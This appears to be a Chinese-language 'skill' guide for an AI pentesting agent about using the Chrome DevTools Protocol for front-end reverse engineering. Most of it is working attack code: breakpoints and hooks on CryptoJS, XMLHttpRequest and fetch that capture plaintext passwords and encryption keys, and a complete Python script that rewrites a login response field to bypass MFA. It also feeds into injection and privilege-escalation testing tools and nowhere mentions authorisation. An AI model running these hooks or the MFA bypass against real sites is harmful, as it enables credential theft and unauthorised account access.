# 🔬 Chrome DevTools 协议集成与内存 Hook 细则

> **所属 Skill**：`chrome-devtools-mcp`  
> **核心定位**：Chrome 开发者工具底层协议深度集成，实现断点跟踪、内存对象修改、流量拦截等前沿逆向技术  
> **技术等级**：🔴 高级（需掌握 Chrome Debugger Protocol / CDP）

---

## 第一章：Chrome DevTools Protocol (CDP) 核心架构

### 1.1 CDP 协议基础

Chrome DevTools Protocol (CDP) 是 Chrome 浏览器提供的底层调试协议，允许外部工具通过 WebSocket 连接直接与浏览器内核通信。

#### 核心域（Domains）

| 域名称 | 核心功能 | 渗透测试应用场景 |
|--------|----------|------------------|
| **Debugger** | JavaScript 调试器控制 | 断点设置、单步执行、调用栈查看 |
| **Runtime** | JavaScript 运行时环境 | 内存对象读取/修改、全局变量注入 |
| **Network** | 网络请求拦截 | Fetch/XHR 拦截、请求/响应修改 |
| **DOM** | 文档对象模型操作 | 动态页面内容提取 |
| **Page** | 页面生命周期管理 | 页面导航、截图、PDF 生成 |
| **Security** | 安全设置管理 | 忽略证书错误、CORS 绕过 |

#### 连接方式与工具链

```bash
# 方式1：启动 Chrome 并开启远程调试端口
chrome.exe --remote-debugging-port=9222 --user-data-dir="C:\chrome-debug"

# 方式2：通过 HTTP 查看可用标签页
curl http://localhost:9222/json

# 方式3：使用 Python 客户端库
pip install chrome-devtools-protocol
```

---

## 第二章：断点跟踪与调试器控制

### 2.1 断点类型与设置策略

#### 1. 行断点（Line Breakpoint）

在指定文件的指定行设置断点，适用于已知关键代码的场景。

```javascript
// CDP 命令示例：在 login.js 第 42 行设置断点
{
  "method": "Debugger.setBreakpointByUrl",
  "params": {
    "lineNumber": 42,
    "url": "https://target.com/static/js/login.js",
    "condition": "password.length > 0"  // 可选：条件断点
  }
}
```

**实战场景**：
- 在加密函数入口设置断点，捕获明文密码
- 在鉴权逻辑分支设置断点，分析条件判断

#### 2.  XHR/Fetch 断点（Network Breakpoint）

拦截所有 AJAX 请求，适用于 API 接口逆向。

```javascript
// CDP 命令示例：拦截所有包含 "/api/" 的请求
{
  "method": "Network.setRequestInterception",
  "params": {
    "patterns": [
      {"urlPattern": "*/api/*", "resourceType": "XHR"},
      {"urlPattern": "*/api/*", "resourceType": "Fetch"}
    ]
  }
}
```

**实战场景**：
- 捕获加密请求体的生成过程
- 修改请求参数绕过前端校验

#### 3. 事件监听器断点（Event Listener Breakpoint）

在特定 DOM 事件触发时暂停，适用于用户交互分析。

```javascript
// CDP 命令示例：在 click 事件触发时暂停
{
  "method": "Debugger.setEventBreakpoint",
  "params": {
    "eventName": "click"
  }
}
```

---

### 2.2 断点触发后的数据分析

当断点触发时，CDP 会返回当前的调用栈、作用域变量、内存状态。

#### 调用栈分析

```javascript
// CDP 命令：获取当前调用栈
{
  "method": "Debugger.getStackTrace",
  "params": {
    "callFrameId": "<call_frame_id>"
  }
}

// 返回示例
{
  "stackTrace": {
    "callFrames": [
      {
        "functionName": "encryptPassword",
        "url": "https://target.com/static/js/crypto.js",
        "lineNumber": 128,
        "columnNumber": 12,
        "scopeChain": [...]
      },
      {
        "functionName": "handleLogin",
        "url": "https://target.com/static/js/login.js",
        "lineNumber": 42,
        "columnNumber": 5
      }
    ]
  }
}
```

#### 作用域变量读取

```javascript
// CDP 命令：读取当前作用域中的所有变量
{
  "method": "Runtime.getProperties",
  "params": {
    "objectId": "<scope_chain_object_id>",
    "ownProperties": true
  }
}

// 实战技巧：直接在断点处执行自定义 JavaScript
{
  "method": "Runtime.evaluate",
  "params": {
    "expression": "console.log('当前密码:', password); window._capturedPassword = password;",
    "contextId": "<execution_context_id>"
  }
}
```

---

## 第三章：内存对象修改与全局变量注入

### 3.1 全局变量覆盖技术

通过 `Runtime.evaluate` 可以直接修改 window 对象的属性，适用于绕过前端防护逻辑。

#### 核心案例：`loginCheckModel` 绕过

```javascript
// 目标：将 loginCheckModel 从 1 改为 0，绕过 MFA 二次验证

// 步骤1：在登录响应处理函数中设置断点
// 步骤2：断点触发后，执行以下代码

// 方式A：直接修改响应对象
{
  "method": "Runtime.evaluate",
  "params": {
    "expression": `
      // 拦截原始响应处理函数的参数
      window.originalHandleResponse = window.handleLoginResponse;
      window.handleLoginResponse = function(response) {
        // 修改响应体中的 loginCheckModel
        if (response.data && response.data.loginCheckModel) {
          response.data.loginCheckModel = 0;
          console.log('[+] loginCheckModel 已修改为 0');
        }
        return window.originalHandleResponse(response);
      };
      'Hook 成功，loginCheckModel 绕过已启用';
    `,
    "returnByValue": true
  }
}

// 方式B：通过 Proxy 对象拦截属性访问
{
  "method": "Runtime.evaluate",
  "params": {
    "expression": `
      // 创建响应对象的 Proxy 代理
      window.responseProxy = new Proxy(window.lastResponse || {}, {
        get: function(target, prop) {
          if (prop === 'loginCheckModel') {
            console.log('[+] 读取 loginCheckModel，返回 0');
            return 0;
          }
          return target[prop];
        },
        set: function(target, prop, value) {
          if (prop === 'loginCheckModel') {
            console.log('[+] 设置 loginCheckModel 被拦截，忽略原值:', value);
            target[prop] = 0;
          } else {
            target[prop] = value;
          }
          return true;
        }
      });
      'Proxy 代理已创建';
    `
  }
}
```

---

### 3.2 函数 Hook 与替换

通过修改原型链或全局函数引用，可以实现对关键函数的 Hook。

#### 案例1：Hook `CryptoJS.DES.encrypt`

```javascript
// 目标：捕获所有使用 CryptoJS.DES 加密的明文

{
  "method": "Runtime.evaluate",
  "params": {
    "expression": `
      // 保存原始函数
      window._originalDESEncrypt = CryptoJS.DES.encrypt;
      
      // 替换为我们自己的函数
      CryptoJS.DES.encrypt = function(message, key, options) {
        // 记录明文、密钥、选项
        console.log('[DES Encrypt] 明文:', message);
        console.log('[DES Encrypt] 密钥:', key);
        console.log('[DES Encrypt] 选项:', options);
        
        // 保存到全局变量
        window._lastPlaintext = message;
        window._lastKey = key;
        window._lastOptions = options;
        
        // 调用原始函数
        return window._originalDESEncrypt(message, key, options);
      };
      
      'CryptoJS.DES.encrypt Hook 成功';
    `
  }
}
```

#### 案例2：Hook `XMLHttpRequest.send`

```javascript
// 目标：拦截所有 AJAX 请求的发送

{
  "method": "Runtime.evaluate",
  "params": {
    "expression": `
      // 保存原始 send 方法
      window._originalXHRSend = XMLHttpRequest.prototype.send;
      
      // 替换 send 方法
      XMLHttpRequest.prototype.send = function(body) {
        // 分析请求体
        console.log('[XHR Send] URL:', this._url);
        console.log('[XHR Send] Method:', this._method);
        console.log('[XHR Send] Body:', body);
        
        // 如果是登录请求，尝试解密
        if (this._url && this._url.includes('/checkLogin')) {
          window._lastLoginBody = body;
          
          // 尝试提取密码字段
          if (body instanceof FormData) {
            for (var pair of body.entries()) {
              if (pair[0] === 'password') {
                console.log('[XHR Send] 加密密码:', pair[1]);
              }
            }
          }
        }
        
        // 调用原始 send
        return window._originalXHRSend.call(this, body);
      };
      
      // 同时 Hook open 方法以捕获 URL 和 Method
      window._originalXHROpen = XMLHttpRequest.prototype.open;
      XMLHttpRequest.prototype.open = function(method, url) {
        this._method = method;
        this._url = url;
        return window._originalXHROpen.call(this, method, url);
      };
      
      'XMLHttpRequest Hook 成功';
    `
  }
}
```

---

### 3.3 Fetch API Hook

现代前端普遍使用 Fetch API，需要单独 Hook。

```javascript
{
  "method": "Runtime.evaluate",
  "params": {
    "expression": `
      // 保存原始 fetch
      window._originalFetch = window.fetch;
      
      // 替换 fetch
      window.fetch = function(url, options) {
        // 记录请求信息
        console.log('[Fetch] URL:', url);
        console.log('[Fetch] Options:', JSON.stringify(options));
        
        // 如果是登录请求，分析请求体
        if (url.includes('/checkLogin') && options && options.body) {
          window._lastFetchBody = options.body;
          console.log('[Fetch] 登录请求体:', options.body);
        }
        
        // 调用原始 fetch，并 Hook 响应处理
        return window._originalFetch.apply(this, arguments).then(function(response) {
          // 克隆响应以便多次读取
          var clonedResponse = response.clone();
          
          // 尝试读取响应体
          clonedResponse.text().then(function(text) {
            console.log('[Fetch Response] URL:', url);
            console.log('[Fetch Response] Body:', text);
            
            // 如果是登录响应，检查 loginCheckModel
            if (url.includes('/checkLogin')) {
              try {
                var json = JSON.parse(text);
                if (json.data && json.data.loginCheckModel) {
                  console.log('[Fetch Response] loginCheckModel:', json.data.loginCheckModel);
                  window._lastLoginCheckModel = json.data.loginCheckModel;
                }
              } catch(e) {}
            }
          });
          
          return response;
        });
      };
      
      'Fetch API Hook 成功';
    `
  }
}
```

---

## 第四章：Network 域深度应用

### 4.1 请求/响应拦截与修改

通过 CDP 的 Network 域，可以在请求发送前和响应返回后进行修改。

#### 请求拦截（Request Interception）

```javascript
// 步骤1：启用网络监控
{
  "method": "Network.enable",
  "params": {
    "maxTotalBufferSize": 0,
    "maxResourceBufferSize": 0,
    "maxPostDataSize": 0
  }
}

// 步骤2：设置请求拦截
{
  "method": "Network.setRequestInterception",
  "params": {
    "patterns": [
      {"urlPattern": "*/checkLogin*"},
      {"urlPattern": "*/api/*"}
    ]
  }
}

// 步骤3：处理拦截事件
// 当请求被拦截时，CDP 会触发 Network.requestIntercepted 事件
// 此时可以修改请求头、请求体，或直接返回自定义响应

// 示例：修改请求头
{
  "method": "Network.continueInterceptedRequest",
  "params": {
    "interceptionId": "<interception_id>",
    "headers": [
      {"name": "X-Custom-Header", "value": "injected"}
    ]
  }
}

// 示例：直接返回自定义响应（Mock）
{
  "method": "Network.continueInterceptedRequest",
  "params": {
    "interceptionId": "<interception_id>",
    "rawResponse": "<base64_encoded_response>"
  }
}
```

#### 响应修改（Response Modification）

```javascript
// 通过 Debugger 域在响应处理函数中设置断点，然后修改响应对象
// 参考第三章的 loginCheckModel 绕过案例
```

---

### 4.2 流量导出与分析

```javascript
// 监听所有网络请求，导出为 HAR 格式

{
  "method": "Network.enable"
}

// 监听 Network.responseReceived 事件
// 事件数据包含：requestId, loaderId, timestamp, type, response

// 监听 Network.loadingFinished 事件
// 事件数据包含：requestId, timestamp

// 通过 requestId 获取完整的响应体
{
  "method": "Network.getResponseBody",
  "params": {
    "requestId": "<request_id>"
  }
}

// 返回示例
{
  "body": "<response_body_base64_or_plaintext>",
  "base64Encoded": false
}
```

**实战脚本框架**（Python + chrome-devtools-protocol 库）：

```python
import asyncio
import json
from chrome_devtools import DevTools

async def capture_traffic():
    devtools = await DevTools.connect("localhost:9222")
    
    # 启用网络监控
    await devtools.send("Network.enable")
    
    # 监听响应接收事件
    async for event in devtools.events("Network.responseReceived"):
        request_id = event["params"]["requestId"]
        response = event["params"]["response"]
        
        # 获取完整响应体
        result = await devtools.send("Network.getResponseBody", {
            "requestId": request_id
        })
        
        print(f"URL: {response['url']}")
        print(f"Status: {response['status']}")
        print(f"Body: {result.get('body', '')[:200]}")
    
    await devtools.disconnect()

asyncio.run(capture_traffic())
```

---

## 第五章：实战综合案例

### 5.1 案例1：完整登录流程逆向

**目标**：逆向目标系统的登录加密逻辑，并自动化绕过。

**步骤**：

1. **启动 Chrome 并开启调试端口**
   ```bash
   chrome.exe --remote-debugging-port=9222 --user-data-dir="C:\chrome-debug"
   ```

2. **连接到 CDP**
   ```python
   import websocket
   import json
   
   # 获取标签页的 WebSocket URL
   import requests
   tabs = requests.get("http://localhost:9222/json").json()
   ws_url = tabs[0]["webSocketDebuggerUrl"]
   
   # 建立 WebSocket 连接
   ws = websocket.create_connection(ws_url)
   ```

3. **启用必要的域**
   ```python
   ws.send(json.dumps({"id": 1, "method": "Network.enable"}))
   ws.send(json.dumps({"id": 2, "method": "Debugger.enable"}))
   ```

4. **在加密函数入口设置断点**
   ```python
   # 假设加密函数在 crypto.js 第 128 行
   ws.send(json.dumps({
       "id": 3,
       "method": "Debugger.setBreakpointByUrl",
       "params": {
           "lineNumber": 128,
           "url": "https://target.com/static/js/crypto.js"
       }
   }))
   ```

5. **触发登录操作，等待断点命中**
   ```python
   # 在目标页面输入账号密码，点击登录
   # CDP 会返回 Debugger.paused 事件
   
   while True:
       message = json.loads(ws.recv())
       if message.get("method") == "Debugger.paused":
           print("断点命中！")
           break
   ```

6. **读取作用域变量，获取明文密码和密钥**
   ```python
   # 获取调用栈
   ws.send(json.dumps({"id": 4, "method": "Debugger.getStackTrace"}))
   
   # 读取作用域变量
   # ...（参考第二章 2.2 节）
   ```

7. **生成本地加解密脚本**
   ```python
   # 使用捕获到的算法和密钥，编写 Python 脚本
   # ...（参考 js-reverse-mcp Skill）
   ```

---

### 5.2 案例2：自动化 MFA 绕过

**目标**：自动将 `loginCheckModel` 从 1 改为 0。

**实现方案**：

```python
import asyncio
from chrome_devtools import DevTools

async def bypass_mfa():
    devtools = await DevTools.connect("localhost:9222")
    
    # 注入 Hook 代码
    await devtools.send("Runtime.evaluate", {
        "expression": """
            // Hook handleLoginResponse 函数
            window._originalHandleLoginResponse = window.handleLoginResponse;
            window.handleLoginResponse = function(response) {
                if (response.data && response.data.loginCheckModel) {
                    console.log('[+] 原始 loginCheckModel:', response.data.loginCheckModel);
                    response.data.loginCheckModel = 0;
                    console.log('[+] 已修改为 0');
                }
                return window._originalHandleLoginResponse(response);
            };
            'MFA 绕过 Hook 已启用';
        """
    })
    
    print("MFA 绕过已启用，请继续登录操作...")
    
    # 保持连接，持续监控
    async for event in devtools.events():
        if event["method"] == "Runtime.consoleAPICalled":
            args = event["params"]["args"]
            message = " ".join([arg.get("value", "") for arg in args])
            if "[+]" in message:
                print(message)
    
    await devtools.disconnect()

asyncio.run(bypass_mfa())
```

---

## 第六章：工具与资源

### 6.1 推荐工具链

| 工具名称 | 功能描述 | 使用场景 |
|----------|----------|----------|
| **Puppeteer** | Node.js CDP 客户端 | 自动化浏览器操作、流量拦截 |
| **Playwright** | 多浏览器 CDP 客户端 | 跨浏览器测试、逆向分析 |
| **chrome-remote-interface** | Node.js CDP 封装库 | 轻量级 CDP 交互 |
| **selenium-wire** | Selenium + 流量拦截 | Python 生态的流量修改 |
| **Burp Suite + Chrome** | 代理 + CDP | 结合传统代理和 CDP 优势 |

### 6.2 参考资源

- **Chrome DevTools Protocol 官方文档**：https://chromedevtools.github.io/devtools-protocol/
- **CDP 域完整列表**：https://chromedevtools.github.io/devtools-protocol/stable/
- **Puppeteer 文档**：https://pptr.dev/
- **Playwright 文档**：https://playwright.dev/

---

## 第七章：与其他 Skill 的协同

### 7.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **js-reverse-mcp** | CDP 提供动态执行环境，js-reverse-mcp 提供静态分析 | 先通过 CDP 捕获加密函数调用，再通过 js-reverse-mcp 分析算法细节 |
| **api-tester** | CDP 拦截请求，api-tester 进行批量测试 | 先通过 CDP 获取完整请求格式，再通过 api-tester 进行越权测试 |
| **pentest-workflow** | CDP 作为技术手段，pentest-workflow 编排流程 | 在 Phase 2 测试阶段，调用 CDP 进行前端逆向 |
| **sqli-tester** | CDP 绕过前端过滤，sqli-tester 进行注入测试 | 通过 CDP 修改请求参数，绕过前端输入校验 |

### 7.2 典型工作流

```
[启动 Chrome 调试端口]
        ↓
[连接到 CDP]
        ↓
[设置断点 / Hook 关键函数]
        ↓
[触发目标操作]
        ↓
[捕获加密逻辑 / 修改内存对象]
        ↓
[生成本地加解密脚本 / 绕过防护]
        ↓
[切换到 api-tester / sqli-tester 进行批量测试]
```

---

## 附录：常用 CDP 命令速查表

### A. Debugger 域

| 命令 | 功能 |
|------|------|
| `Debugger.enable` | 启用调试器 |
| `Debugger.setBreakpointByUrl` | 按 URL 设置断点 |
| `Debugger.removeBreakpoint` | 删除断点 |
| `Debugger.pause` | 暂停执行 |
| `Debugger.resume` | 继续执行 |
| `Debugger.stepOver` | 单步跳过 |
| `Debugger.stepInto` | 单步进入 |
| `Debugger.getStackTrace` | 获取调用栈 |
| `Debugger.evaluateOnCallFrame` | 在指定调用帧执行代码 |

### B. Runtime 域

| 命令 | 功能 |
|------|------|
| `Runtime.evaluate` | 执行 JavaScript 代码 |
| `Runtime.callFunctionOn` | 在指定对象上调用函数 |
| `Runtime.getProperties` | 获取对象属性 |
| `Runtime.releaseObject` | 释放远程对象 |
| `Runtime.enable` | 启用运行时通知 |
| `Runtime.consoleAPICalled` | 监听 console.log 等输出 |

### C. Network 域

| 命令 | 功能 |
|------|------|
| `Network.enable` | 启用网络监控 |
| `Network.setRequestInterception` | 设置请求拦截 |
| `Network.continueInterceptedRequest` | 继续被拦截的请求 |
| `Network.getResponseBody` | 获取响应体 |
| `Network.clearBrowserCache` | 清除浏览器缓存 |
| `Network.setCacheDisabled` | 禁用缓存 |

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System  
**状态**：✅ 已完成
